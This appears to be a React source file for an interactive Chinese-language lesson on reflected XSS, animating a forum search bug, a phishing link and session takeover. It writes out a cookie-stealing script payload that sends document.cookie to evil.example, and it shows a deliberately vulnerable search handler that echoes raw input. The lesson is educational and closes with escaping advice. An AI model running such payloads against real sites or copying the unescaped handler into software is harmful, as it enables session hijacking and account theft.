import { Recap } from '../../../lesson/Recap'
import type { SimLessonData } from '../../../lesson/SimLesson'
import { DevTools, DtCookies, DtElements, DtNetwork, Ghost, Mk, Note } from '../../../real/Browser'
import type { UrlPart } from '../../../real/Browser'
import type { CodeRow } from '../../../real/panels'
import { Forum, ForumGuest, ForumHome, ForumInbox, ForumSearch, Mail } from '../../../real/sites'
import { Column, Stack } from '../../../scene/Scene'
import {
  AttackerBrowser,
  CAST,
  CHIP_LEAKED,
  CHIP_OK,
  CHIP_READ,
  CHIP_STOLEN,
  COOKIE,
  COOKIE_VALUE,
  EvilTerminal,
  FORUM,
  SCRIPT,
  ServerPanel,
  VictimBrowser,
  XIAOMEI,
  clip,
} from '../kit'

/* ═══════════════════════════════════════════════════════════════
   反射型 XSS
   惡意程式藏在網址裡；伺服器把它原樣放回頁面；受害者的瀏覽器執行它。
   ═══════════════════════════════════════════════════════════════ */

const SEARCH_PATH: UrlPart = ['/search?q=', 'path']
const EVIL_URL: UrlPart[] = [FORUM, SEARCH_PATH, [SCRIPT, 'danger']]
const TEST_HTML = '<u>測試</u>'

/** /search 的伺服器程式；step：目前執行到哪一行 */
function searchCode(step: 0 | 1 | 2, q?: string, tone?: 'danger'): CodeRow[] {
  return [
    { text: `app.get('/search', (req, res) => {` },
    { text: `  const q = req.query.q`, tone: step === 1 ? 'active' : undefined, val: step >= 1 && q ? `q = "${clip(q, 22)}"` : undefined, valTone: tone },
    { text: '  res.send(`<h2>「${q}」的搜尋結果</h2>…`)', tone: step === 2 ? 'active' : undefined },
    { text: `})` },
  ]
}

const INBOX_CODE = (step: 0 | 1 | 2): CodeRow[] => [
  { text: `app.get('/inbox', (req, res) => {` },
  {
    text: `  const user = sessions[req.cookies.session]`,
    tone: step === 1 ? 'active' : undefined,
    val: step >= 1 ? 'user = "小美"' : undefined,
    valTone: 'danger',
  },
  { text: `  res.send(renderInbox(user))`, tone: step === 2 ? 'active' : undefined },
  { text: `})` },
]

/** 小美的瀏覽器停在「貓罐頭」搜尋結果的樣子（在別幕當背景） */
const victimIdle = (
  <VictimBrowser tab="貓罐頭 - 喵喵論壇" url={[FORUM, SEARCH_PATH, ['貓罐頭']]}>
    <Forum user={XIAOMEI} search="貓罐頭">
      <ForumSearch q="貓罐頭" results={2} />
    </Forum>
  </VictimBrowser>
)

/** 惡意網址拆解 */
function UrlAnatomy({ n }: { n: number }) {
  const rows: { code: string; say: string; cls: string }[] = [
    { code: 'forum.example/search?q=', say: '真的論壇網址，看起來完全正常', cls: 'ok' },
    { code: '<script>', say: '從這裡開始不是字，是一段程式', cls: 'bad' },
    { code: `  new Image().src =`, say: '假裝要載入一張圖片…', cls: 'bad' },
    { code: `  'https://evil.example/c?'`, say: '…網址卻是攻擊者的主機', cls: 'bad' },
    { code: `  + document.cookie`, say: '…還把這個網站的 cookie 接在後面', cls: 'hot' },
    { code: '</script>', say: '', cls: 'bad' },
  ]
  return (
    <div className="anat">
      <h4>這條網址裡有什麼？</h4>
      {rows.slice(0, n).map((r) => (
        <div key={r.code} className={`anat-row ${r.cls}`}>
          <code>{r.code}</code>
          <span>{r.say}</span>
        </div>
      ))}
    </div>
  )
}

export const xssReflected: SimLessonData = {
  id: 'xss-reflected',
  title: '反射型 XSS',
  cast: CAST,
  next: { label: '下一課：DOM 型 XSS', to: '/learn/xss-dom' },
  beats: [
    /* ───────── 1. 正常的搜尋 ───────── */
    {
      id: 'search',
      label: '搜尋功能',
      title: '論壇的搜尋，會把你輸入的字放回頁面',
      text: (
        <>
          小美搜尋「貓罐頭」。瀏覽器把關鍵字放在網址裡送出去，伺服器再把它<strong>原封不動貼進 HTML</strong> 回傳。這種「你給什麼、我就放回什麼」的行為，就叫<strong>反射</strong>。
        </>
      ),
      duration: 7,
      scene: (t) => {
        const typed = t.typed('貓罐頭', 0.9, 6)
        const clicked = t.at(2.3)
        const arrived = t.at(3.4)
        const step = t.at(4.5) ? 2 : t.at(3.9) ? 1 : 0
        const back = t.at(5.9)
        return {
          left: (
            <Stack
              items={[
                {
                  id: 'victim',
                  node: (
                    <VictimBrowser
                      tab={back ? '貓罐頭 - 喵喵論壇' : '喵喵論壇'}
                      url={clicked ? [FORUM, SEARCH_PATH, ['貓罐頭', back ? 'warn' : 'path']] : [FORUM, ['/', 'path']]}
                      loading={clicked && !back}
                      note={
                        t.at(6.3) && (
                          <Note arrow="left" style={{ left: 204, top: 47 }}>
                            你輸入的字，被原樣放回頁面
                          </Note>
                        )
                      }
                    >
                      <Forum user={XIAOMEI} search={typed} searchFocus={t.at(0.7) && !clicked} searchPressed={clicked && !t.at(2.5)}>
                        {back ? <ForumSearch q={<Mk>貓罐頭</Mk>} results={2} /> : <ForumHome />}
                      </Forum>
                    </VictimBrowser>
                  ),
                },
              ]}
            />
          ),
          right: (
            <Column
              items={[
                {
                  id: 'server',
                  node: (
                    <ServerPanel
                      request={arrived ? { text: `GET /search?q=貓罐頭\nCookie: ${COOKIE}`, marks: [{ text: '貓罐頭', tone: 'warn' }] } : null}
                      code={searchCode(step as 0 | 1 | 2, '貓罐頭')}
                      response={step === 2 ? { text: '<h2>「貓罐頭」的搜尋結果</h2>\n<p>找到 2 篇文章</p> …', marks: [{ text: '貓罐頭', tone: 'warn' }] } : null}
                    />
                  ),
                },
              ]}
            />
          ),
          nodes: { server: { busy: arrived && !t.at(5) } },
          links: [
            { from: 'victim', to: 'server' },
            { from: 'server', to: 'code', kind: 'zoom' },
          ],
          flows: [
            { id: 'req', from: 'victim', to: 'server', token: 'request', label: 'GET /search?q=貓罐頭', start: 2.4, end: 3.4 },
            { id: 'res', from: 'server', to: 'victim', token: 'response', label: '200 OK · HTML', start: 4.9, end: 5.9 },
          ],
          cursor: t.at(2.9)
            ? { to: 'victim:search-btn', hide: true }
            : t.at(1.7)
              ? { to: 'victim:search-btn', press: clicked }
              : t.at(0.3)
                ? { to: 'victim:search', dx: 0.3 }
                : { to: 'victim:view' },
        }
      },
    },

    /* ───────── 2. 攻擊者試探 ───────── */
    {
      id: 'probe',
      label: '攻擊者試探',
      title: '如果輸入的不是字，而是 HTML 標籤？',
      text: (
        <>
          攻擊者在同一個搜尋框輸入 <code>&lt;u&gt;測試&lt;/u&gt;</code>。結果「測試」真的被加上了底線——代表網站把他的輸入<strong>當成 HTML 的一部分</strong>，而不是單純的文字。
        </>
      ),
      duration: 7.6,
      scene: (t) => {
        const typed = t.typed(TEST_HTML, 0.9, 9)
        const clicked = t.at(2.8)
        const arrived = t.at(3.9)
        const step = t.at(4.9) ? 2 : t.at(4.4) ? 1 : 0
        const back = t.at(6.2)
        return {
          left: (
            <Stack
              items={[
                {
                  id: 'attacker',
                  node: (
                    <AttackerBrowser
                      tab={back ? '搜尋 - 喵喵論壇' : '喵喵論壇'}
                      url={clicked ? [FORUM, SEARCH_PATH, [TEST_HTML, 'warn']] : [FORUM, ['/', 'path']]}
                      loading={clicked && !back}
                      note={
                        t.at(6.6) && (
                          <Note arrow="left" style={{ left: 178, top: 47 }}>
                            出現底線了：輸入被當成 HTML 標籤
                          </Note>
                        )
                      }
                    >
                      <Forum user={null} search={typed} searchFocus={t.at(0.7) && !clicked} searchPressed={clicked && !t.at(3)}>
                        {back ? (
                          <ForumSearch
                            q={
                              <Mk>
                                <u>測試</u>
                              </Mk>
                            }
                          />
                        ) : (
                          <ForumHome />
                        )}
                      </Forum>
                    </AttackerBrowser>
                  ),
                },
                { id: 'victim', node: victimIdle },
              ]}
            />
          ),
          right: (
            <Column
              items={[
                {
                  id: 'server',
                  node: (
                    <ServerPanel
                      request={arrived ? { text: `GET /search?q=${TEST_HTML}`, marks: [{ text: TEST_HTML, tone: 'warn' }] } : null}
                      code={searchCode(step as 0 | 1 | 2, TEST_HTML)}
                      response={step === 2 ? { text: `<h2>「${TEST_HTML}」的搜尋結果</h2>\n<p>找不到相關的文章</p> …`, marks: [{ text: TEST_HTML, tone: 'warn' }] } : null}
                    />
                  ),
                },
              ]}
            />
          ),
          nodes: { server: { busy: arrived && !t.at(5.3) } },
          links: [
            { from: 'attacker', to: 'server' },
            { from: 'server', to: 'code', kind: 'zoom' },
          ],
          flows: [
            { id: 'req', from: 'attacker', to: 'server', token: 'request', label: `GET /search?q=${TEST_HTML}`, start: 2.9, end: 3.9 },
            { id: 'res', from: 'server', to: 'attacker', token: 'response', label: '200 OK · HTML', start: 5.2, end: 6.2 },
          ],
          cursor: t.at(3.4)
            ? { to: 'attacker:search-btn', hide: true }
            : t.at(2.2)
              ? { to: 'attacker:search-btn', press: clicked }
              : t.at(0.3)
                ? { to: 'attacker:search', dx: 0.3 }
                : { to: 'attacker:view' },
        }
      },
    },

    /* ───────── 3. 把程式塞進網址 ───────── */
    {
      id: 'craft',
      label: '塞進網址',
      title: '把一段程式塞進網址',
      text: (
        <>
          既然標籤會生效，就改放 <code>&lt;script&gt;</code>。這段程式只做一件事：把「打開這個頁面的人」的 cookie 送到攻擊者的主機。<strong>整個攻擊都藏在一條網址裡。</strong>
        </>
      ),
      duration: 7,
      scene: (t) => {
        const typed = t.typed(SCRIPT, 1.1, 44)
        const typing = t.at(0.8) && !t.at(3.1)
        const n = t.at(5.4) ? 6 : t.at(5.0) ? 5 : t.at(4.6) ? 4 : t.at(4.2) ? 3 : t.at(3.8) ? 2 : t.at(3.4) ? 1 : 0
        return {
          left: (
            <Stack
              items={[
                {
                  id: 'attacker',
                  node: (
                    <AttackerBrowser
                      tab="搜尋 - 喵喵論壇"
                      url={t.at(0.8) ? [FORUM, SEARCH_PATH, [typed, 'danger']] : [FORUM, SEARCH_PATH, [TEST_HTML, 'warn']]}
                      urlFocus={typing}
                      urlTail={typing}
                      note={n > 0 && <UrlAnatomy n={n} />}
                    >
                      <Forum user={null} search={TEST_HTML}>
                        <ForumSearch q={<u>測試</u>} />
                      </Forum>
                    </AttackerBrowser>
                  ),
                },
                { id: 'victim', node: victimIdle },
              ]}
            />
          ),
          right: <Column items={[{ id: 'term', node: <EvilTerminal /> }]} />,
          nodes: { server: {}, evil: {} },
          links: [{ from: 'evil', to: 'term', kind: 'zoom' }],
          cursor: t.at(3.3) ? { to: 'attacker:url', hide: true } : t.at(0.3) ? { to: 'attacker:url', dx: 0.62, press: t.at(0.8) } : { to: 'attacker:view' },
        }
      },
    },

    /* ───────── 4. 寄出誘餌 ───────── */
    {
      id: 'bait',
      label: '寄出誘餌',
      title: '把網址包裝成一封通知信',
      text: (
        <>
          攻擊者<strong>冒充論壇</strong>寄了封通知信給小美。寄件人是偽造的，但按鈕連到的網域是真的 <code>forum.example</code>——滑鼠移到按鈕上，左下角才看得到<strong>連結後面拖著一長串程式</strong>。
        </>
      ),
      duration: 6.5,
      scene: (t) => {
        const fresh = t.at(1.0)
        const open = t.at(2.3)
        const hover = t.at(3.6)
        return {
          left: (
            <Stack
              items={[
                {
                  id: 'victim',
                  node: (
                    <VictimBrowser
                      tab="收件匣 - 喵郵"
                      site="mail"
                      url={[
                        ['mail.example', 'host'],
                        ['/inbox', 'path'],
                      ]}
                      cookie={null}
                      status={
                        hover && (
                          <>
                            https://forum.example/search?q=<b>{clip(SCRIPT, 46)}</b>
                          </>
                        )
                      }
                      note={
                        t.at(4.2) && (
                          <Note tone="danger" arrow="down" style={{ left: 10, bottom: 30 }}>
                            按鈕真正連到的地方
                          </Note>
                        )
                      }
                    >
                      <Mail fresh={fresh} open={open} hover={hover} from="喵喵論壇 <notice@forum.example>" fromNote={open && <span className="m-spoof">寄件人可以偽造</span>} />
                    </VictimBrowser>
                  ),
                },
                {
                  id: 'attacker',
                  node: (
                    <AttackerBrowser tab="搜尋 - 喵喵論壇" url={EVIL_URL}>
                      <Forum user={null} search={TEST_HTML}>
                        <ForumSearch q={<u>測試</u>} />
                      </Forum>
                    </AttackerBrowser>
                  ),
                },
              ]}
            />
          ),
          right: <Column items={[{ id: 'term', node: <EvilTerminal /> }]} />,
          nodes: { server: {}, evil: {} },
          links: [{ from: 'evil', to: 'term', kind: 'zoom' }],
          flows: [{ id: 'mail', from: 'evil', to: 'victim', token: 'mail', label: '一封「通知信」', start: 0.15, end: 1.0 }],
          cursor: t.at(2.9) ? { to: 'victim:link' } : t.at(1.5) ? { to: 'victim:mail', press: open } : { to: 'victim:view' },
        }
      },
    },

    /* ───────── 5. 小美點了連結 ───────── */
    {
      id: 'click',
      label: '小美點了',
      title: '小美一點，請求就送到了論壇',
      text: (
        <>
          瀏覽器照著網址向論壇發出請求。伺服器和之前一模一樣，把 <code>q</code> 的內容貼進 HTML——只是這次貼進去的<strong>不是關鍵字，而是一段程式</strong>。
        </>
      ),
      duration: 8.4,
      scene: (t) => {
        const clicked = t.at(0.6)
        const arrived = t.at(2.0)
        const step = t.at(3.2) ? 2 : t.at(2.6) ? 1 : 0
        const back = t.at(4.9)
        const dev = t.at(5.5)
        return {
          left: (
            <Stack
              items={[
                {
                  id: 'victim',
                  node: clicked ? (
                    <VictimBrowser
                      tab={back ? '搜尋 - 喵喵論壇' : '載入中…'}
                      url={EVIL_URL}
                      loading={!back}
                      note={
                        t.at(6.4) && (
                          <Note tone="danger" arrow="left" style={{ left: 196, top: 44 }}>
                            標題裡多了一段看不見的程式
                          </Note>
                        )
                      }
                      devtools={
                        dev && (
                          <DevTools tab="Elements" height={142}>
                            <DtElements
                              lines={[
                                { d: 0, html: '<main class="results">' },
                                { d: 1, html: '<h2>' },
                                { d: 2, html: `「${SCRIPT}」的搜尋結果`, tone: 'danger', marks: [{ text: SCRIPT, tone: 'danger' }] },
                                { d: 1, html: '</h2>' },
                                { d: 1, html: '<p>找不到相關的文章，換個關鍵字試試看。</p>' },
                              ]}
                            />
                          </DevTools>
                        )
                      }
                    >
                      {back && (
                        <Forum user={XIAOMEI}>
                          <ForumSearch q={<Ghost />} />
                        </Forum>
                      )}
                    </VictimBrowser>
                  ) : (
                    <VictimBrowser
                      tab="收件匣 - 喵郵"
                      site="mail"
                      url={[
                        ['mail.example', 'host'],
                        ['/inbox', 'path'],
                      ]}
                      cookie={null}
                      status={
                        <>
                          https://forum.example/search?q=<b>{clip(SCRIPT, 46)}</b>
                        </>
                      }
                    >
                      <Mail fresh open hover pressed={t.at(0.45)} />
                    </VictimBrowser>
                  ),
                },
              ]}
            />
          ),
          right: (
            <Column
              items={[
                {
                  id: 'server',
                  node: (
                    <ServerPanel
                      request={arrived ? { text: `GET /search?q=${SCRIPT}\nCookie: ${COOKIE}`, marks: [{ text: SCRIPT, tone: 'danger' }] } : null}
                      code={searchCode(step as 0 | 1 | 2, SCRIPT, 'danger')}
                      response={step === 2 ? { text: `<h2>「${SCRIPT}」的搜尋結果</h2> …`, marks: [{ text: SCRIPT, tone: 'danger' }] } : null}
                    />
                  ),
                },
              ]}
            />
          ),
          nodes: { server: { busy: arrived && !t.at(3.8), tone: step === 2 && !back ? 'danger' : 'idle' }, evil: {} },
          links: [
            { from: 'victim', to: 'server' },
            { from: 'server', to: 'code', kind: 'zoom' },
          ],
          flows: [
            { id: 'req', from: 'victim', to: 'server', token: 'malicious', label: 'GET /search?q=<script>…', start: 0.9, end: 2.0 },
            { id: 'res', from: 'server', to: 'victim', token: 'malicious', label: '200 OK · HTML（夾著一段程式）', start: 3.8, end: 4.9 },
          ],
          cursor: t.at(1.2) ? { to: 'victim:view', hide: true } : { to: 'victim:link', press: t.at(0.45) },
        }
      },
    },

    /* ───────── 6. 瀏覽器執行了它 ───────── */
    {
      id: 'run',
      label: '程式執行',
      title: '瀏覽器把它當成論壇自己的程式來執行',
      text: (
        <>
          這段 <code>&lt;script&gt;</code> 是 forum.example 回傳的，所以瀏覽器<strong>以論壇的身分</strong>執行它：讀出 cookie（沒有設 HttpOnly 的話），送到 evil.example。小美的畫面上什麼都沒發生，只有 Network 裡多了一筆請求。
        </>
      ),
      duration: 6.8,
      scene: (t) => {
        const read = t.at(0.6)
        const sent = t.at(1.3)
        const got = t.at(2.7)
        return {
          left: (
            <Stack
              items={[
                {
                  id: 'victim',
                  node: (
                    <VictimBrowser
                      tab="搜尋 - 喵喵論壇"
                      url={EVIL_URL}
                      cookie={got ? CHIP_LEAKED : read ? CHIP_READ : CHIP_OK}
                      note={
                        t.at(3.4) && (
                          <Note arrow="down" tone="danger" style={{ left: 150, bottom: 6 }}>
                            cookie 就接在這筆請求的網址後面
                          </Note>
                        )
                      }
                      devtools={
                        <DevTools tab="Network" height={132}>
                          <DtNetwork
                            rows={[
                              { name: 'search?q=%3Cscript%3Enew%20Image…', status: '200', type: 'document', domain: 'forum.example', initiator: 'Other' },
                              { name: 'forum.css', status: '200', type: 'stylesheet', domain: 'forum.example', initiator: 'search', tone: 'dim' },
                              ...(sent
                                ? [
                                    {
                                      name: `c?${COOKIE}`,
                                      status: got ? '200' : '(pending)',
                                      type: 'img',
                                      domain: 'evil.example',
                                      initiator: 'search:1',
                                      tone: 'danger' as const,
                                      fresh: true,
                                    },
                                  ]
                                : []),
                            ]}
                          />
                        </DevTools>
                      }
                    >
                      <Forum user={XIAOMEI}>
                        <ForumSearch q={<Ghost />} />
                      </Forum>
                    </VictimBrowser>
                  ),
                },
              ]}
            />
          ),
          right: (
            <Column
              items={[
                {
                  id: 'term',
                  node: (
                    <EvilTerminal
                      portAt={0.72}
                      lines={
                        got
                          ? [
                              { text: `GET /c?${COOKIE}`, kind: 'hit' },
                              {
                                text: (
                                  <>
                                    ↳ 來源頁面：forum.example/search　拿到 <mark>{COOKIE_VALUE}</mark>
                                  </>
                                ),
                                kind: 'ok',
                              },
                            ]
                          : []
                      }
                    />
                  ),
                },
              ]}
            />
          ),
          nodes: {
            server: {},
            evil: { tone: got ? 'danger' : 'idle', busy: got, badge: got ? { text: '收到 cookie！', tone: 'yellow' } : null },
          },
          links: [
            { from: 'victim', to: 'evil' },
            { from: 'evil', to: 'term', kind: 'zoom' },
          ],
          flows: [{ id: 'leak', from: 'victim', to: 'evil', token: 'cookie', label: `GET /c?${clip(COOKIE, 18)}`, start: 1.3, end: 2.7 }],
          cursor: null,
        }
      },
    },

    /* ───────── 7. 帳號被接管 ───────── */
    {
      id: 'takeover',
      label: '帳號被盜',
      title: '攻擊者拿著 cookie，變成了「小美」',
      text: (
        <>
          攻擊者把偷來的 cookie 貼進自己的瀏覽器，重新整理。論壇<strong>只認 cookie、不認人</strong>——伺服器用它查到的使用者是小美，於是把她的私訊整頁交了出去。
        </>
      ),
      duration: 8.6,
      scene: (t) => {
        const pasted = t.at(1.4)
        const reload = t.at(2.8)
        const arrived = t.at(3.9)
        const step = t.at(4.9) ? 2 : t.at(4.3) ? 1 : 0
        const back = t.at(6.2)
        return {
          left: (
            <Stack
              items={[
                {
                  id: 'attacker',
                  node: (
                    <AttackerBrowser
                      tab={back ? '小美的私訊 - 喵喵論壇' : '私訊 - 喵喵論壇'}
                      url={[FORUM, ['/inbox', 'path']]}
                      loading={reload && !back}
                      cookie={pasted ? CHIP_STOLEN : undefined}
                      note={
                        t.at(6.8) && (
                          <Note tone="danger" arrow="up" style={{ right: 12, top: 46 }}>
                            論壇把攻擊者當成小美了
                          </Note>
                        )
                      }
                      devtools={
                        <DevTools tab="Application" height={104}>
                          <DtCookies
                            origin="https://forum.example"
                            rows={pasted ? [{ name: 'session', value: COOKIE_VALUE, domain: 'forum.example', tone: 'danger', fresh: true }] : []}
                            empty="（空的）攻擊者自己沒有登入"
                          />
                        </DevTools>
                      }
                    >
                      <Forum user={back ? { name: '小美', stolen: true } : null}>{back ? <ForumInbox owner="小美" /> : <ForumGuest />}</Forum>
                    </AttackerBrowser>
                  ),
                },
                {
                  id: 'victim',
                  node: (
                    <VictimBrowser tab="搜尋 - 喵喵論壇" url={EVIL_URL} cookie={CHIP_LEAKED}>
                      <Forum user={XIAOMEI}>
                        <ForumSearch q="" />
                      </Forum>
                    </VictimBrowser>
                  ),
                },
              ]}
            />
          ),
          right: (
            <Column
              items={[
                {
                  id: 'server',
                  node: (
                    <ServerPanel
                      request={arrived ? { text: `GET /inbox\nCookie: ${COOKIE}`, marks: [{ text: COOKIE, tone: 'danger' }] } : null}
                      code={INBOX_CODE(step as 0 | 1 | 2)}
                      response={step === 2 ? { text: '<h2>小美的私訊</h2>\n<li>阿橘：週末的貓聚你會來嗎？…</li> …', marks: [{ text: '小美的私訊', tone: 'danger' }] } : null}
                    />
                  ),
                },
              ]}
            />
          ),
          nodes: { server: { busy: arrived && !t.at(5.3) }, evil: {} },
          links: [
            { from: 'attacker', to: 'server' },
            { from: 'server', to: 'code', kind: 'zoom' },
          ],
          flows: [
            { id: 'req', from: 'attacker', to: 'server', token: 'cookie', label: `GET /inbox · Cookie: ${clip(COOKIE, 18)}`, start: 2.9, end: 3.9 },
            { id: 'res', from: 'server', to: 'attacker', token: 'response', label: '200 OK · 小美的私訊', start: 5.2, end: 6.2 },
          ],
          cursor: t.at(3.4)
            ? { to: 'attacker:reload', hide: true }
            : t.at(2.1)
              ? { to: 'attacker:reload', press: reload }
              : t.at(0.4)
                ? { to: 'attacker:cookies', dx: 0.3, dy: 0.75, press: pasted }
                : { to: 'attacker:view' },
        }
      },
    },

    /* ───────── 8. 回顧 ───────── */
    {
      id: 'recap',
      label: '回顧',
      title: '回顧：反射型 XSS 是怎麼成立的',
      text: (
        <>
          三件事同時成立才會中招：惡意內容藏在<strong>請求</strong>裡、伺服器<strong>沒處理就放回頁面</strong>、受害者<strong>打開了那條連結</strong>。少了任何一個，攻擊就不成立。
        </>
      ),
      duration: 2.2,
      scene: () => ({
        left: (
          <Stack
            items={[
              {
                id: 'attacker',
                node: (
                  <AttackerBrowser tab="小美的私訊 - 喵喵論壇" url={[FORUM, ['/inbox', 'path']]} cookie={CHIP_STOLEN}>
                    <Forum user={{ name: '小美', stolen: true }}>
                      <ForumInbox owner="小美" />
                    </Forum>
                  </AttackerBrowser>
                ),
              },
              {
                id: 'victim',
                node: (
                  <VictimBrowser tab="搜尋 - 喵喵論壇" url={EVIL_URL} cookie={CHIP_LEAKED}>
                    <Forum user={XIAOMEI}>
                      <ForumSearch q="" />
                    </Forum>
                  </VictimBrowser>
                ),
              },
            ]}
          />
        ),
        right: (
          <Column
            items={[
              {
                id: 'recap',
                node: (
                  <Recap
                    title="反射型 XSS 的三個環節"
                    points={[
                      <>
                        <b>惡意程式藏在網址裡。</b>它不存在網站上，攻擊者得想辦法讓受害者打開那條連結。
                      </>,
                      <>
                        <b>伺服器把輸入原樣放回頁面。</b>它沒有分辨哪些是「資料」、哪些是「程式」。
                      </>,
                      <>
                        <b>瀏覽器以網站的身分執行。</b>所以這段程式讀得到這個網站的 cookie（沒設 HttpOnly 的話）。
                      </>,
                    ]}
                    foot={
                      <>
                        輸出到 HTML 之前，把 <code>&lt;</code> <code>&gt;</code> 換成 <code>&amp;lt;</code> <code>&amp;gt;</code>——瀏覽器就只會把它當文字顯示。「四層防禦」那一課會實際示範。
                      </>
                    }
                  />
                ),
              },
            ]}
          />
        ),
        nodes: { server: {}, evil: { tone: 'danger' } },
        cursor: null,
      }),
    },
  ],
}
